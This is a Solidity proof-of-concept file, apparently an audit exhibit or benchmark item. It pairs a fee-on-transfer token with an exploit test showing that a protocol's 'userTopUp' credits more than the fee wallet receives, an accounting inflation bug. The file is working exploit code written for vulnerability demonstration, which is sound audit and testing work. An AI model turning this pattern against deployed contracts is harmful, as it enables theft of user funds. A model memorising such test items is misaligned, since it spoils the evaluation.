// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L06_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;
    address constant BURN = address(0x000000000000000000000000000000000000dEaD);

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
        totalSupply += amt;
    }

    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        allowance[from][msg.sender] -= amt;
        uint256 fee = amt / 1000;
        uint256 net = amt - fee;
        balanceOf[from] -= amt;
        balanceOf[to] += net;
        if (fee > 0) balanceOf[BURN] += fee;
        return true;
    }
}

contract Exploit_9020_L06_r1 is ExhibitHarness {
    FeeToken_9020_L06_r1 feeToken;
    address constant ATTACKER = address(0xBEEF);
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        feeToken = new FeeToken_9020_L06_r1();
        blueprint.addPaymentAddress(address(feeToken));

        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(feeToken));

        vm.startPrank(ATTACKER);
        feeToken.mint(ATTACKER, 1000);
        feeToken.approve(address(blueprint), type(uint256).max);
        uint256 before = feeToken.balanceOf(FEE_WALLET);
        blueprint.userTopUp(address(feeToken), 1);
        uint256 received = feeToken.balanceOf(FEE_WALLET) - before;
        uint256 credited = blueprint.userTopUpMp(ATTACKER, address(feeToken));
        vm.stopPrank();

        assertGt(credited, received, "no inflation for dust");
    }
}
